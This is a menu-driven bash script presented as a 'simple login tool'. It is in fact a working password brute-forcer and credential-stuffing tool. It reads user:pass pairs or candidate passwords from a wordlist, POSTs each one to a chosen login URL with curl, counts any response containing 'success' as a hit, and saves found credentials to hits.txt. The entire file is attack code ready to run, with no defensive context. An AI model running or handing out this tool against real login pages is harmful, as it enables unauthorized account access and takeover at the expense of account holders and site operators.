#!/bin/bash

GREEN="\033[0;32m"
RED="\033[0;31m"
CYAN="\033[0;36m"
NC="\033[0m"

URL=""
WORDLIST=""
MODE="combo"
USERNAME=""

banner() {
  clear
  echo -e "${CYAN}"
  echo "=============================="
  echo "     SIMPLE LOGIN TOOL"
  echo "=============================="
  echo -e "${NC}"
}

pause() {
  read -p "Press enter to continue..."
}

# ===== LOGIN CHECK =====
check_login() {
  user="$1"
  pass="$2"

  response=$(curl -s -X POST "$URL" \
    -d "username=$user&password=$pass")

  # SIMPLE DETECTION (you can change this)
  if echo "$response" | grep -qi "success"; then
    return 0
  else
    return 1
  fi
}

# ===== RUN =====
run_test() {

  if [ -z "$URL" ] || [ -z "$WORDLIST" ]; then
    echo -e "${RED}Set URL and wordlist first!${NC}"
    pause
    return
  fi

  if [ "$MODE" == "single" ] && [ -z "$USERNAME" ]; then
    echo -e "${RED}Set username first!${NC}"
    pause
    return
  fi

  if [ ! -f "$WORDLIST" ]; then
    echo -e "${RED}Wordlist not found!${NC}"
    pause
    return
  fi

  echo "[*] Running..."
  > hits.txt

  while IFS= read -r line; do

    if [ "$MODE" == "single" ]; then
      user="$USERNAME"
      pass="$line"
    else
      user="${line%%:*}"
      pass="${line##*:}"
    fi

    echo "[*] Trying: $user:$pass"

    if check_login "$user" "$pass"; then
      echo -e "${GREEN}[+] FOUND -> $user:$pass${NC}"
      echo "$user:$pass" >> hits.txt
      break
    else
      echo -e "${RED}[-] Invalid${NC}"
    fi

  done < "$WORDLIST"

  echo -e "${CYAN}[*] Done. Check hits.txt${NC}"
  pause
}

# ===== MENU =====
menu() {
  while true; do
    banner

    echo "1) Set URL           : $URL"
    echo "2) Set Wordlist      : $WORDLIST"
    echo "3) Mode              : $MODE"
    echo "4) Set Username      : $USERNAME"
    echo "5) Run"
    echo "6) Exit"
    echo ""

    read -p "Choose: " choice

    case $choice in
      1) read -p "Enter URL: " URL ;;
      2) read -p "Enter wordlist: " WORDLIST ;;
      3)
        echo "1) Combo (user:pass)"
        echo "2) Single user"
        read -p "Choose: " m
        if [ "$m" == "1" ]; then MODE="combo"; fi
        if [ "$m" == "2" ]; then MODE="single"; fi
        ;;
      4) read -p "Enter username: " USERNAME ;;
      5) run_test ;;
      6) exit ;;
      *) echo "Invalid"; sleep 1 ;;
    esac
  done
}

menu
